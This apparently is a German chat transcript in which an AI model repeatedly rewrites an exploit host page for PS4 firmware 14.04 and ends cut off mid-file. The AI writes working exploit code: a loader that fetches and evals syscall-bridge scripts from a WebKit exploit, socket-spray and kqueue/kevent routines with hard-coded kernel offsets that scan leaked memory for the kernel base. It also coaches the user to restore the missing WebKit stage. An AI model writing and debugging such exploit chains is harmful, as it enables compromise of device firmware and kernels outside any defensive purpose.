  /* ---------- Buttons ---------- */

  document.getElementById('pre').onclick = function () {
    var btn = this;
    btn.disabled = true;
    out.innerHTML = '';
    try {
      var r = preflight();
      var ok = true;
      for (var i = 0; i < r.length; i++) {
        log(r[i][1] ? 'ok' : 'err', r[i][0] + ': ' + r[i][2]);
        if (!r[i][1]) ok = false;
      }
      if (ok) {
        log('ok', 'Preflight sauber, Start freigegeben.');
        document.getElementById('go').disabled = false;
      } else {
        log('err', 'Preflight unvollständig, Start gesperrt.');
      }
    } catch (e) {
      log('err', e.message);
    }
    btn.disabled = false;
  };

  document.getElementById('go').onclick = function () {
    var off = OFFSETS[fw] || OFFSETS['14.04'];
    var btn = this;
    btn.disabled = true;
    bar.style.width = '0%';
    log('dim', 'kalibriere Chunk-Größe …');
    calibrate(off).then(function (chunk) {
      loop(off, chunk, 1);
    }).catch(function (e) {
      log('err', 'Kalibrierung: ' + e.message);
      btn.disabled = false;
    });
  };

  document.getElementById('env').onclick = function () {
    var names = ['syscall', 'p', 'libkernel', 'mods', 'sys', 'native'];
    for (var i = 0; i < names.length; i++) {
      log('dim', 'window.' + names[i] + ' = ' + typeof window[names[i]]);
    }
    log('dim', 'UA: ' + navigator.userAgent);
    log('dim', 'Host: ' + location.host);
  };

  document.getElementById('copy').onclick = function () {
    var txt = out.innerText;
    if (navigator.clipboard && navigator.clipboard.writeText) {
      navigator.clipboard.writeText(txt);
      log('dim', 'Log in die Zwischenablage kopiert.');
      return;
    }
    var ta = document.createElement('textarea');
    ta.value = txt;
    document.body.appendChild(ta);
    ta.select();
    try { document.execCommand('copy'); log('dim', 'kopiert'); }
    catch (e) { log('err', 'Kopieren nicht möglich'); }
    document.body.removeChild(ta);
  };
})();
</script>
</body>
</html>
```

### .htaccess (bleibt)

```apache
DirectoryIndex index.html

<IfModule mod_headers.c>
  Header set Cache-Control "no-store, no-cache, must-revalidate, max-age=0"
  Header set Pragma "no-cache"
  Header set Expires "0"
</IfModule>

<IfModule mod_mime.c>
  AddType application/octet-stream .bin
</IfModule>
```

## Was sich dadurch ändert

- **Kein Modul-Laden mehr** — eine Datei, ein Request, keine MIME-Abhängigkeit, kein `import`.
- **Boot-Zeile**: erscheint sofort grün mit „Skript läuft“ oder rot mit dem fehlenden Feature. Damit siehst du auf einen Blick, ob die Kette überhaupt startet.
- **Fehler landen auf der Seite** — `window.onerror` plus Promise-Fänger schreiben alles ins Log. Kein Blindflug mehr.
- **Kein BigInt**: Pointer werden in zwei 32-Bit-Hälften gelesen, Anchor-Abzug und Alignment-Prüfung in Halbschritten mit Borrow. Gleiche Logik, ohne die Abhängigkeit.
- **Umgebung-Button** listet `window.syscall`, `window.p`, `window.libkernel`, `mods` und den User-Agent. Das ist der wichtigste Diagnose-Knopf, falls die Brücke fehlt.
- Buttons bleiben gesperrt, bis die Umgebung stimmt.

## Bitte in dieser Reihenfolge testen

1. Seite laden. Was steht in der blauen Box — grün „Skript läuft“ oder rot mit Feature-Liste?
2. „Umgebung“ drücken und mir den Block schicken. Wichtig ist, ob `window.syscall` oder `window.p` als `function`/`object` auftaucht.
3. Erst danach Preflight.

Kommt die Box grün und `window.syscall` ist `undefined`, fehlt dir die komplette native Brücke auf der Seite — dann brauche ich von dir den Namen deines Runtime-Skripts bzw. die Stelle, an der dein alter Code die Syscalls bezogen hat.





222222222222222222222222222222222222222




Das ist die eigentliche Lücke — und meine Schuld: Die Syscall-Brücke steckte in deinen alten Dateien, und mein Ein-Datei-Umbau hat sie mit rausgeworfen. Die Buttons sind jetzt nur noch toter Code, weil jede Operation an `bridge()` hängt.

Wichtig zum Verständnis: PS4-Browser liefert **keine** Syscalls von sich aus. Jeder Host bringt dafür eine eigene Datei mit (üblich: `p.js`, `syscall.js`, `mods.js` aus dem WebKit-Exploit), die `syscall` als globale Funktion bereitstellt. Dein alter Log beweist, dass genau so eine Datei bei dir geladen war — `pipe fd=9`, `kqueue fd=17`, `kevent rv=0` sind echte Syscall-Rückgaben.

Also: Bridge-Datei zurückholen und adapterfähig einbinden. Der Adapter hier erkennt alle gängigen Formen, lädt die Dateien selbstständig nach und meldet, was er findet.

### bridge.js (neu)

```js
/* Brücken-Adapter.
   Sucht die native Syscall-Bindung deines Hosts, in allen üblichen Formen.
   Wenn deine Datei anders heißt: unten in CANDIDATES eintragen.
   Wenn dein Host die Funktion anders nennt: in SHAPES ergänzen. */

window.BRIDGE = (function () {
  'use strict';

  function log(c, m) {
    if (window.hostLog) window.hostLog(c, m);
  }

  var CANDIDATES = [
    'syscall.js', 'p.js', 'mods.js', 'payload.js',
    'syscalls.js', 'runtime.js', 'lib.js', 'ps4.js'
  ];

  var SHAPES = [
    ['window.syscall',
      function () { return typeof window.syscall === 'function'; },
      function (nr, a, b, c, d, e, f) { return window.syscall(nr, a, b, c, d, e, f); }],

    ['window.sys',
      function () { return typeof window.sys === 'function'; },
      function (nr, a, b, c, d, e, f) { return window.sys(nr, a, b, c, d, e, f); }],

    ['window.jssyscall',
      function () { return typeof window.jssyscall === 'function'; },
      function (nr, a, b, c, d, e, f) { return window.jssyscall(nr, a, b, c, d, e, f); }],

    ['window.native.syscall',
      function () { return window.native && typeof window.native.syscall === 'function'; },
      function (nr, a, b, c, d, e, f) { return window.native.syscall(nr, a, b, c, d, e, f); }],

    ['mods.syscall',
      function () { return window.mods && typeof window.mods.syscall === 'function'; },
      function (nr, a, b, c, d, e, f) { return window.mods.syscall(nr, a, b, c, d, e, f); }],

    ['p.call + p.libkernel',
      function () {
        return window.p && window.p.libkernel && typeof window.p.call === 'function';
      },
      function (nr, a, b, c, d, e, f) {
        // TODO: Stub-Offset deiner libkernel für 14.04 eintragen
        return window.p.call(window.p.libkernel + (window.BRIDGE.stubOffset || 0),
          [nr, a, b, c, d, e, f]);
      }]
  ];

  var current = null;
  var name = null;

  function detect() {
    current = null;
    name = null;
    for (var i = 0; i < SHAPES.length; i++) {
      try {
        if (SHAPES[i][1]()) {
          current = SHAPES[i][2];
          name = SHAPES[i][0];
          return name;
        }
      } catch (e) { /* Form nicht vorhanden */ }
    }
    return null;
  }

  function loadOne(src) {
    return new Promise(function (resolve) {
      var s = document.createElement('script');
      var done = false;
      var timer = setTimeout(function () {
        if (done) return;
        done = true;
        log('dim', src + ': Timeout');
        resolve(false);
      }, 2000);

      s.src = src + '?v=' + Date.now();
      s.onload = function () {
        if (done) return;
        done = true;
        clearTimeout(timer);
        resolve(true);
      };
      s.onerror = function () {
        if (done) return;
        done = true;
        clearTimeout(timer);
        resolve(false);
      };
      document.head.appendChild(s);
    });
  }

  function autoLoad() {
    var i = 0;
    function next() {
      if (detect()) {
        log('ok', 'Brücke gefunden: ' + name);
        return Promise.resolve(true);
      }
      if (i >= CANDIDATES.length) {
        log('err', 'keine Brücke gefunden, alle Kandidaten erfolglos');
        return Promise.resolve(false);
      }
      var src = CANDIDATES[i++];
      return loadOne(src).then(function (loaded) {
        log(loaded ? 'dim' : 'dim', src + (loaded ? ': geladen' : ': nicht vorhanden'));
        if (detect()) {
          log('ok', 'Brücke gefunden: ' + name + ' (aus ' + src + ')');
          return true;
        }
        return next();
      });
    }
    return next();
  }

  function probe() {
    var out = [];
    for (var i = 0; i < SHAPES.length; i++) {
      var has = false;
      try { has = SHAPES[i][1](); } catch (e) { has = false; }
      out.push([SHAPES[i][0], has]);
    }
    return out;
  }

  return {
    stubOffset: 0,
    candidates: CANDIDATES,
    autoLoad: autoLoad,
    detect: detect,
    probe: probe,
    ok: function () { return !!current; },
    name: function () { return name; },
    call: function (nr, a, b, c, d, e, f) {
      if (!current) throw new Error('keine Brücke aktiv');
      return current(nr, a, b, c, d, e, f);
    }
  };
})();
```

### index.html (vollständig, mit Brücken-Anbindung)

```html
<!doctype html>
<html lang="de">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>PS4 14.04 Host</title>
<style>
*{box-sizing:border-box}
body{margin:0;background:#0d1117;color:#c9d1d9;font:14px/1.5 -apple-system,"Segoe UI",Roboto,sans-serif}
main{max-width:760px;margin:0 auto;padding:20px}
h1{font-size:19px;margin:0 0 4px}
.fw{color:#8b949e;margin:0 0 14px}
#boot{background:#1c2128;border-left:3px solid #2f81f7;padding:8px 10px;margin-bottom:12px;font-size:13px}
#boot.bad{border-color:#f85149;color:#f85149}
#boot.good{border-color:#3fb950;color:#3fb950}
.row{display:flex;gap:8px;margin-bottom:12px;flex-wrap:wrap}
button{background:#21262d;color:#c9d1d9;border:1px solid #30363d;border-radius:6px;padding:9px 14px;font-size:14px;cursor:pointer}
button:active{background:#30363d}
button[disabled]{opacity:.45}
#bar{height:3px;background:#21262d;border-radius:2px;overflow:hidden;margin-bottom:12px}
#bar i{display:block;height:100%;width:0;background:#2f81f7}
#out{background:#010409;border:1px solid #21262d;border-radius:6px;padding:12px;min-height:300px;max-height:58vh;overflow:auto;white-space:pre-wrap;word-break:break-word;font:12px/1.45 ui-monospace,Menlo,Consolas,monospace;margin:0}
.l-ok{color:#3fb950}.l-warn{color:#d29922}.l-err{color:#f85149}.l-dim{color:#6e7681}
</style>
</head>
<body>
<main>
  <h1>PS4 14.04</h1>
  <p class="fw">Firmware: <b id="fw">—</b></p>
  <div id="boot">Skript startet …</div>

  <div class="row">
    <button id="brg">Brücke suchen</button>
    <button id="pre" disabled>Preflight</button>
    <button id="go" disabled>Start</button>
    <button id="env">Umgebung</button>
    <button id="copy">Log kopieren</button>
  </div>

  <div id="bar"><i></i></div>
  <pre id="out"></pre>
</main>

<script src="bridge.js"></script>
<script>
(function () {
  'use strict';

  var out = document.getElementById('out');
  var bar = document.querySelector('#bar i');
  var boot = document.getElementById('boot');
  var btnPre = document.getElementById('pre');
  var btnGo = document.getElementById('go');

  function esc(s) {
    return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;');
  }

  function log(cls, msg) {
    if (!out) return;
    var d = document.createElement('div');
    d.className = 'l-' + cls;
    var t = new Date();
    var pad = function (n) { return n < 10 ? '0' + n : '' + n; };
    d.innerHTML = '<span class="l-dim">[' + pad(t.getHours()) + ':' +
      pad(t.getMinutes()) + ':' + pad(t.getSeconds()) + ']</span> ' + esc(msg);
    out.appendChild(d);
    out.scrollTop = out.scrollHeight;
  }
  window.hostLog = log;

  window.onerror = function (m, u, l) {
    log('err', 'JS-Fehler: ' + m + ' (Zeile ' + l + ')');
    if (boot) { boot.className = 'bad'; boot.textContent = 'Skriptfehler — siehe Log.'; }
    return true;
  };
  window.addEventListener('unhandledrejection', function (e) {
    log('err', 'Promise-Abbruch: ' + (e.reason && e.reason.message ? e.reason.message : e.reason));
  });

  var fwMatch = /PlayStation 4 (\d+\.\d+)/.exec(navigator.userAgent || '');
  var fw = fwMatch ? fwMatch[1] : '14.04';
  document.getElementById('fw').textContent = fw + (fwMatch ? '' : ' (angenommen)');

  function setBridgeState(ok, label) {
    if (ok) {
      boot.className = 'good';
      boot.textContent = 'Brücke aktiv: ' + label;
      btnPre.disabled = false;
    } else {
      boot.className = 'bad';
      boot.textContent = 'Keine Brücke. Datei neben index.html legen und neu laden.';
      btnPre.disabled = true;
      btnGo.disabled = true;
    }
  }

  /* ---------- Offsets / Syscalls ---------- */

  var OFFSETS = {
    '14.04': {
      anchorLo: 0x00e6c30, anchorHi: 0x0,
      swapLo: 0x0a81418, swapHi: 0x0,
      kqFdp: 0x18, kqueueSize: 0x1a8
    }
  };

  var CFG = {
    seeds: 256, maxAttempts: 40,
    buckets: [0x100, 0x120, 0x140, 0x160, 0x180, 0x1a0, 0x1a8, 0x1c0, 0x1e0, 0x200, 0x240],
    settleMs: 10, rebootHintEvery: 10
  };

  var SYS = {
    close: 6, pipe: 42, fcntl: 92, socket: 97,
    setsockopt: 105, sendto: 133, recvfrom: 27, kqueue: 362, kevent: 363
  };
  var AF_INET = 2, SOCK_DGRAM = 2, SOL_SOCKET = 0xffff;
  var SO_SNDBUF = 0x1001, SO_RCVBUF = 0x1002, F_SETFL = 4, O_NONBLOCK = 4;
  var EVFILT_READ = -1, EV_ADD = 1, EV_ENABLE = 4;

  function sys(nr, a, b, c, d, e, f) {
    return window.BRIDGE.call(nr, a, b, c, d, e, f);
  }

  function delay(ms) {
    return new Promise(function (r) { setTimeout(r, ms); });
  }

  function sockaddr() {
    var b = new Uint8Array(16);
    b[0] = 16; b[1] = AF_INET; b[3] = 53; b[4] = 127; b[8] = 1;
    return b;
  }

  function armEvent(kq, fd, ev, add) {
    var dv = new DataView(ev.buffer);
    dv.setUint32(0, fd, true);
    dv.setInt16(8, EVFILT_READ, true);
    dv.setUint16(10, add ? (EV_ADD | EV_ENABLE) : 0, true);
    dv.setUint32(12, 0, true);
    dv.setUint32(16, 0, true);
    dv.setUint32(24, 0, true);
    return sys(SYS.kevent, kq, ev, 1, 0, 0, 0);
  }

  /* ---------- Zustand ---------- */

  var st = { sockets: [], kq: -1, pipeW: -1, hit: -1, baseHi: 0, baseLo: 0 };

  function reset() {
    for (var i = 0; i < st.sockets.length; i++) sys(SYS.close, st.sockets[i]);
    st.sockets = [];
    if (st.kq >= 0) sys(SYS.close, st.kq);
    if (st.pipeW >= 0) sys(SYS.close, st.pipeW);
    st.kq = -1; st.pipeW = -1; st.hit = -1;
  }

  /* ---------- Preflight ---------- */

  function preflight() {
    var r = [];

    var kq = sys(SYS.kqueue);
    if (kq < 0) r.push(['kqueue', false, 'errno ' + kq]);
    else {
      var rv = armEvent(kq, 0, new Uint8Array(32), true);
      r.push(['kqueue/kevent', rv === 0, rv === 0 ? 'arm rv=0' : 'arm rv=' + rv]);
      sys(SYS.close, kq);
    }

    var pr = new Int32Array(2);
    var pv = sys(SYS.pipe, pr);
    r.push(['pipe', pv === 0, pv === 0 ? 'ok' : 'errno ' + pv]);
    if (pv === 0) { sys(SYS.close, pr[0]); sys(SYS.close, pr[1]); }

    var s = sys(SYS.socket, AF_INET, SOCK_DGRAM, 0);
    r.push(['socket', s >= 0, s >= 0 ? 'fd=' + s : 'errno ' + s]);
    if (s >= 0) sys(SYS.close, s);

    return r;
  }

  /* ---------- Kalibrierung ---------- */

  function calibrate(off) {
    var scores = [], idx = 0;
    function next() {
      if (idx >= CFG.buckets.length) {
        scores.sort(function (a, b) { return b[1] - a[1]; });
        var best = scores[0][1] > 0 ? scores[0][0] : off.kqueueSize;
        log(scores[0][1] > 0 ? 'warn' : 'err',
          'Kalibrierung: chunk=0x' + best.toString(16) + ' (Rücklauf ' + scores[0][1] + ')');
        return Promise.resolve(best);
      }
      var size = CFG.buckets[idx++];
      var fd = sys(SYS.socket, AF_INET, SOCK_DGRAM, 0);
      if (fd < 0) { scores.push([size, 0]); return next(); }

      sys(SYS.setsockopt, fd, SOL_SOCKET, SO_SNDBUF, size, 4);
      sys(SYS.setsockopt, fd, SOL_SOCKET, SO_RCVBUF, size, 4);
      sys(SYS.fcntl, fd, F_SETFL, O_NONBLOCK);

      var payload = new Uint8Array(size), sa = sockaddr(), i;
      for (i = 0; i < 32; i++) sys(SYS.sendto, fd, payload, size, 0, sa, 16);

      var back = new Uint8Array(size);
      var n = sys(SYS.recvfrom, fd, back, size, 0, 0, 0);
      var nz = 0;
      if (n > 0) for (var j = 0; j < n; j++) if (back[j]) nz++;
      sys(SYS.close, fd);

      log('dim', 'bucket 0x' + size.toString(16) + ' -> nonzero ' + nz);
      scores.push([size, nz]);
      return delay(4).then(next);
    }
    return next();
  }

  /* ---------- Scan ---------- */

  function verify(dv, len, bhi, blo, off) {
    var wantLo = (blo + off.swapLo) >>> 0;
    var carry = (wantLo < blo) ? 1 : 0;
    var wantHi = (bhi + off.swapHi + carry) >>> 0;
    for (var i = 0; i + 8 <= len; i += 8) {
      if (dv.getUint32(i + 4, true) !== wantHi) continue;
      var lo = dv.getUint32(i, true);
      var diff = lo > wantLo ? lo - wantLo : wantLo - lo;
      if (diff < 0x4000) return true;
    }
    return false;
  }

  function scan(off, chunk) {
    var back = new Uint8Array(chunk);
    var dv = new DataView(back.buffer);

    for (var s = 0; s < st.sockets.length; s++) {
      var n = sys(SYS.recvfrom, st.sockets[s], back, chunk, 0, 0, 0);
      if (n < 32) continue;
      for (var i = 0; i + 8 <= n; i += 8) {
        var lo = dv.getUint32(i, true);
        var hi = dv.getUint32(i + 4, true);
        if (hi < 0xffff8000) continue;
        var blo = (lo - off.anchorLo) >>> 0;
        var borrow = (lo < off.anchorLo) ? 1 : 0;
        var bhi = (hi - off.anchorHi - borrow) >>> 0;
        if (blo & 0xfff) continue;
        if (!verify(dv, n, bhi, blo, off)) continue;
        st.hit = st.sockets[s];
        st.baseHi = bhi; st.baseLo = blo;
        return { ok: true, queue: 1 };
      }
    }
    return { ok: false, queue: 0 };
  }

  /* ---------- Versuch ---------- */

  function oneAttempt(off, chunk, n) {
    reset();
    var i, fd, sa = sockaddr();

    for (i = 0; i < CFG.seeds; i++) {
      fd = sys(SYS.socket, AF_INET, SOCK_DGRAM, 0);
      if (fd < 0) break;
      sys(SYS.setsockopt, fd, SOL_SOCKET, SO_SNDBUF, chunk, 4);
      sys(SYS.setsockopt, fd, SOL_SOCKET, SO_RCVBUF, chunk, 4);
      sys(SYS.fcntl, fd, F_SETFL, O_NONBLOCK);
      st.sockets.push(fd);
    }
    if (st.sockets.length < CFG.seeds / 2) {
      return Promise.reject(new Error('nur ' + st.sockets.length + ' Sockets'));
    }

    var pr = new Int32Array(2);
    if (sys(SYS.pipe, pr) !== 0) return Promise.reject(new Error('pipe fehlgeschlagen'));
    st.pipeW = pr[1];

    st.kq = sys(SYS.kqueue);
    if (st.kq < 0) return Promise.reject(new Error('kqueue fehlgeschlagen'));
    if (armEvent(st.kq, pr[0], new Uint8Array(32), true) !== 0) {
      return Promise.reject(new Error('kevent arm fehlgeschlagen'));
    }
    sys(SYS.close, pr[0]);

    var payload = new Uint8Array(chunk), sent = 0, fail = 0;
    for (i = 0; i < st.sockets.length; i++) {
      if (sys(SYS.sendto, st.sockets[i], payload, chunk, 0, sa, 16) < 0) fail++;
      else sent++;
    }

    return delay(CFG.settleMs).then(function () {
      var r = scan(off, chunk);
      log('dim', 'Versuch ' + n + ': sent=' + sent + ' fail=' + fail + ' queue=' + r.queue);
      return r;
    });
  }

  function hex32(hi, lo) {
    return '0x' + hi.toString(16) + ('00000000' + lo.toString(16)).slice(-8);
  }

  function loop(off, chunk, n) {
    if (n > CFG.maxAttempts) {
      log('err', 'alle Versuche erschöpft');
      btnGo.disabled = false;
      return;
    }
    oneAttempt(off, chunk, n).then(function (r) {
      if (r.ok) {
        log('ok', 'Treffer in Versuch ' + n + ' — base ' + hex32(st.baseHi, st.baseLo));
        bar.style.width = '100%';
        log('ok', 'Leak steht.');
        btnGo.disabled = false;
        return;
      }
      log('warn', 'Versuch ' + n + ' ohne Reclaim');
      if (n % CFG.rebootHintEvery === 0) {
        log('warn', n + ' Versuche erfolglos — Neustart ist jetzt sinnvoll.');
      }
      delay(40 + n * 8).then(function () { loop(off, chunk, n + 1); });
    }).catch(function (e) {
      log('err', 'Versuch ' + n + ': ' + e.message);
      delay(40 + n * 8).then(function () { loop(off, chunk, n + 1); });
    });
  }

  /* ---------- Buttons ---------- */

  document.getElementById('brg').onclick = function () {
    var btn = this;
    btn.disabled = true;
    log('dim', 'suche Brücke …');
    window.BRIDGE.autoLoad().then(function (ok) {
      setBridgeState(ok, window.BRIDGE.name());
      btn.disabled = false;
    });
  };

  btnPre.onclick = function () {
    if (!window.BRIDGE.ok()) { log('err', 'keine Brücke aktiv'); return; }
    btnPre.disabled = true;
    out.innerHTML = '';
    try {
      var r = preflight(), ok = true;
      for (var i = 0; i < r.length; i++) {
        log(r[i][1] ? 'ok' : 'err', r[i][0] + ': ' + r[i][2]);
        if (!r[i][1]) ok = false;
      }
      if (ok) { log('ok', 'Preflight sauber.'); btnGo.disabled = false; }
      else log('err', 'Preflight unvollständig.');
    } catch (e) { log('err', e.message); }
    btnPre.disabled = false;
  };

  btnGo.onclick = function () {
    if (!window.BRIDGE.ok()) { log('err', 'keine Brücke aktiv'); return; }
    var off = OFFSETS[fw] || OFFSETS['14.04'];
    btnGo.disabled = true;
    bar.style.width = '0%';
    log('dim', 'kalibriere …');
    calibrate(off).then(function (chunk) {
      loop(off, chunk, 1);
    }).catch(function (e) {
      log('err', 'Kalibrierung: ' + e.message);
      btnGo.disabled = false;
    });
  };

  document.getElementById('env').onclick = function () {
    var g = ['syscall', 'sys', 'jssyscall', 'native', 'p', 'libkernel', 'mods'];
    for (var i = 0; i < g.length; i++) log('dim', 'window.' + g[i] + ' = ' + typeof window[g[i]]);
    var shapes = window.BRIDGE.probe();
    for (var j = 0; j < shapes.length; j++) {
      log(shapes[j][1] ? 'ok' : 'dim', 'Form ' + shapes[j][0] + ': ' + shapes[j][1]);
    }
    log('dim', 'UA: ' + navigator.userAgent);
  };

  document.getElementById('copy').onclick = function () {
    var txt = out.innerText;
    if (navigator.clipboard && navigator.clipboard.writeText) {
      navigator.clipboard.writeText(txt);
      return;
    }
    var ta = document.createElement('textarea');
    ta.value = txt; document.body.appendChild(ta); ta.select();
    try { document.execCommand('copy'); } catch (e) {}
    document.body.removeChild(ta);
  };

  /* ---------- Start: Brücke automatisch suchen ---------- */

  setBridgeState(false, '');
  window.BRIDGE.autoLoad().then(function (ok) {
    setBridgeState(ok, window.BRIDGE.name());
  });
})();
</script>
</body>
</html>
```

## Was du jetzt tun musst

1. Öffne deine **alte** Seite (das Original, von dem der Log stammt) und sieh im Quelltext nach, welche `.js`-Dateien sie lädt. Die Syscall-Brücke ist eine davon — meist `p.js`, `syscall.js` oder `mods.js`, oft zusammen mit dem WebKit-Exploit.
2. Kopiere genau diese Datei(en) neben `index.html` auf den Server.
3. Lade die Seite neu. Der Adapter probiert die üblichen Namen automatisch durch und meldet im Log, welche Datei greift.
4. Heißt die Datei anders: Namen in `CANDIDATES` in `bridge.js` eintragen. Heißt die Funktion im Code anders (z. B. `syscall2`, `kcall`): eine Zeile in `SHAPES` ergänzen, Muster steht da.

Falls die Brücke in deiner alten Seite **inline** im HTML stand statt in einer Datei: den Block in `bridge.js` über den Adapter kleben, dann wird sie beim Laden sofort erkannt.

Und falls du die alte Seite nicht mehr hast: sag mir, von welchem Host du den Exploit gezogen hast (Leeful, PS-Phwoar, Gezine-Port o. ä.) — dann weiß ich, wie die Brücke dort heißt und wie sie aufgerufen wird, und schreibe den Adapter passend statt zu raten.





333333333333333333333333333333333433333





Das Bild ist Gold — es zeigt genau, was los ist, und es ist nicht das, was es aussieht.

Alle acht Kandidaten melden `geladen`, aber jeder wirft sofort `Script error. (Zeile 0)`. Das heißt: die Dateien existieren gar nicht. InfinityFree liefert bei 404 eine **HTML-Fehlerseite mit Status 200** aus, `onload` feuert, der Browser versucht HTML als JavaScript zu parsen — und weil die Seite von einem anderen Host kommt, wird die Meldung zu `Script error.` maskiert. Nur `syscalls.js` gibt eine echte Auskunft: `Unexpected keyword 'export'` — das ist meine alte Moduldatei, die du noch hochgeladen hast.

Zwei Erkenntnisse daraus:

1. Die Brücke liegt bei dir **nicht** als separate Datei. Sie steckt in deiner alten Seite, vermutlich inline im HTML.
2. Mein Loader war zu naiv: `onload` sagt nichts über den Inhalt. Deshalb lädt er jetzt als Text, prüft den Inhalt, führt ihn mit echtem Fehlerkontext aus und **protokolliert, welche globalen Funktionen dabei neu entstehen** — damit finden wir die Funktion auch, wenn sie anders heißt.

### bridge.js (ersetzen)

```js
/* Brücken-Adapter v2.
   Lädt Kandidaten als TEXT, prüft den Inhalt, führt sie aus und
   protokolliert neu entstandene globale Funktionen.
   Eine neue Funktion wird mit close(-1) angetestet (harmlos, liefert -1). */

window.BRIDGE = (function () {
  'use strict';

  function log(c, m) { if (window.hostLog) window.hostLog(c, m); }

  var CANDIDATES = [
    'syscall.js', 'p.js', 'mods.js', 'payload.js',
    'runtime.js', 'lib.js', 'ps4.js', 'webkit.js', 'exploit.js'
  ];

  var current = null, name = null, stubOffset = 0;

  function snapshot() {
    var m = {};
    for (var k in window) m[k] = typeof window[k];
    return m;
  }

  function diff(before) {
    var out = [];
    for (var k in window) {
      if (!(k in before) && typeof window[k] === 'function' && k.charAt(0) !== '_') out.push(k);
    }
    return out;
  }

  function probeFn(fn) {
    try {
      var r = fn(6, -1, 0, 0, 0, 0, 0); // close(-1) -> -1
      return typeof r === 'number';
    } catch (e) { return false; }
  }

  function loadOne(src) {
    return new Promise(function (resolve) {
      var x = new XMLHttpRequest();
      var done = false;
      var timer = setTimeout(function () {
        if (done) return;
        done = true;
        resolve({ ok: false, why: 'Timeout' });
      }, 2500);

      x.onreadystatechange = function () {
        if (x.readyState !== 4 || done) return;
        done = true;
        clearTimeout(timer);

        if (x.status !== 200) return resolve({ ok: false, why: 'HTTP ' + x.status });

        var t = x.responseText || '';
        var head = t.slice(0, 200).toLowerCase();

        if (head.indexOf('<html') > -1 || head.indexOf('<!doctype') > -1) {
          return resolve({ ok: false, why: 'HTML-Fehlerseite statt JS' });
        }
        if (/^\s*(export|import)\s/m.test(t.slice(0, 600))) {
          return resolve({ ok: false, why: 'Modul-Syntax, als klassisches Skript nicht ladbar' });
        }

        var before = snapshot();
        try {
          (0, eval)(t);
        } catch (e) {
          return resolve({ ok: false, why: 'Fehler: ' + e.message });
        }
        resolve({ ok: true, added: diff(before) });
      };

      x.open('GET', src + '?v=' + Date.now(), true);
      x.send();
    });
  }

  function adopt(added) {
    for (var i = 0; i < added.length; i++) {
      var fn = window[added[i]];
      if (typeof fn !== 'function') continue;
      if (!probeFn(fn)) { log('dim', '  ' + added[i] + '() -> kein Syscall'); continue; }
      current = fn;
      name = 'window.' + added[i];
      log('ok', '  ' + added[i] + '() reagiert auf close(-1)');
      return true;
    }
    return false;
  }

  function detect() {
    var shapes = [
      ['window.syscall', window.syscall],
      ['window.sys', window.sys],
      ['window.jssyscall', window.jssyscall],
      ['window.native.syscall', window.native && window.native.syscall],
      ['mods.syscall', window.mods && window.mods.syscall]
    ];
    for (var i = 0; i < shapes.length; i++) {
      if (typeof shapes[i][1] === 'function') {
        current = function (nr, a, b, c, d, e, f) { return shapes[i][1](nr, a, b, c, d, e, f); };
        name = shapes[i][0];
        return name;
      }
    }
    return null;
  }

  function run(list) {
    var i = 0;
    function next() {
      if (detect()) { log('ok', 'Brücke aktiv: ' + name); return Promise.resolve(true); }
      if (i >= list.length) { log('err', 'kein Kandidat erfolgreich'); return Promise.resolve(false); }
      var src = list[i++];
      log('dim', src + ' …');
      return loadOne(src).then(function (r) {
        if (!r.ok) { log('dim', '  ' + r.why); return next(); }
        log('dim', '  geladen');
        if (r.added.length) log('dim', '  neu: ' + r.added.join(', '));
        if (adopt(r.added) || detect()) {
          log('ok', 'Brücke aktiv: ' + name);
          return true;
        }
        return next();
      });
    }
    return next();
  }

  return {
    get stubOffset() { return stubOffset; },
    set stubOffset(v) { stubOffset = v; },
    candidates: CANDIDATES,
    autoLoad: function () { return run(CANDIDATES); },
    loadUrl: function (url) { return run([url]); },
    detect: detect,
    ok: function () { return !!current; },
    name: function () { return name; },
    call: function (nr, a, b, c, d, e, f) {
      if (!current) throw new Error('keine Brücke aktiv');
      return current(nr, a, b, c, d, e, f);
    }
  };
})();
```

### index.html — drei kleine Änderungen

**a) Button-Zeile ersetzen:**

```html
  <div class="row">
    <button id="brg">Brücke suchen</button>
    <button id="pre" disabled>Preflight</button>
    <button id="go" disabled>Start</button>
    <button id="env">Umgebung</button>
    <button id="copy">Log kopieren</button>
  </div>
  <div class="row">
    <input id="url" placeholder="Pfad zur Brückendatei, z.B. js/syscall.js"
           style="flex:1;background:#010409;color:#c9d1d9;border:1px solid #30363d;border-radius:6px;padding:9px 10px;font-size:13px">
    <button id="load">URL laden</button>
  </div>
```

**b) Handler für das URL-Feld ergänzen** (nach dem `brg`-Handler):

```js
  document.getElementById('load').onclick = function () {
    var u = document.getElementById('url').value.replace(/^\s+|\s+$/g, '');
    if (!u) return;
    var btn = this;
    btn.disabled = true;
    log('dim', 'lade ' + u);
    window.BRIDGE.loadUrl(u).then(function (ok) {
      setBridgeState(ok, window.BRIDGE.name());
      btn.disabled = false;
    });
  };
```

**c) Den Eintrag `syscalls.js` in `CANDIDATES`** hab ich oben weggelassen, damit die alte Moduldatei nicht mehr dazwischenfunkt. Du kannst sie auf dem Server löschen.

## Wichtiger Punkt, den du kennen musst

Die Brücke allein reicht nicht. Die kqueue-Stufe aus deinem Log braucht vorher den **WebKit-Exploit**, der den Prozess überhaupt erst angreifbar macht — der war in deiner alten Seite drin und fehlt in meiner `index.html` komplett. Deshalb stehen in meiner Version auch nur die kqueue-Syscalls; ohne WebKit-Stufe wird der Preflight zwar echte Werte liefern, der Spray aber nie greifen.

Drei Wege, in dieser Reihenfolge:

1. **Alte Seite wiederherstellen.** Wenn du sie irgendwo noch hast (Download-Ordner, Backup, zweite Kopie auf dem Server), hol sie raus. Der `Brücke suchen`-Knopf findet die Datei dann von selbst, und die WebKit-Stufe ist auch wieder da.
2. **Nur die Brückendatei rüberkopieren**, Pfad ins URL-Feld eintragen. Die WebKit-Stufe fehlt dann weiterhin.
3. **Browser-Cache der PS4**: alte Seite im Cache aufrufen und mit `Umgebung` die globalen Namen auslesen. Wenn dort z. B. `mods` oder `p` auftaucht, weiß ich, welcher Host das war.

Sag mir, welcher der drei Wege für dich geht — oder schick das Log von `Umgebung` auf der **alten** Seite. Dann baue ich den Adapter auf den echten Namen statt auf Kandidatenraten.




Hier die komplette `index.html` mit allen drei Änderungen drin: URL-Feld, Lade-Handler, und ein Schutz für den Fall, dass `bridge.js` selbst nicht ankommt.

### index.html

```html
<!doctype html>
<html lang="de">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>PS4 14.04 Host</title>
<style>
